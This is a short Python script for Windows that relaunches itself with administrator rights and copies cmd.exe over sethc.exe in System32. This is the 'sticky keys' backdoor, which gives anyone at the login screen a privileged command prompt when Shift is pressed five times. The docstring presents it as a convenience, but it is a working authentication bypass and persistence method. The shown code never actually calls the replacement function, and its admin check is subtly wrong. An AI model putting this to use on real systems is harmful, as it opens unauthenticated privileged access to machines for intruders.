import shutil
import ctypes
import sys

"""
Function that enables the user to access the system terminal (cmd.exe) 
    @ the login [on windows]. @ login: press shift 5 times and you will hear a beep.

"""


#  Our function to copy/rename cmd.exe
def enable_login_terminal():
    source = r"C:\Windows\System32\cmd.exe"  # path to cmd.exe
    destination = r"C:\Windows\System32\sethc.exe"  # the new name for cmd, same location`

    # Copy and replace sethc.exe with cmd.exe
    shutil.copy(source, destination)
    print("[+] sethc.exe replaced successfully!")


# Check if script is running as admin
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception as e:
        return e


# Relaunch with admin privileges if not already running as admin
if not is_admin():
    print("Requesting administrator privileges...")
    ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
    sys.exit()
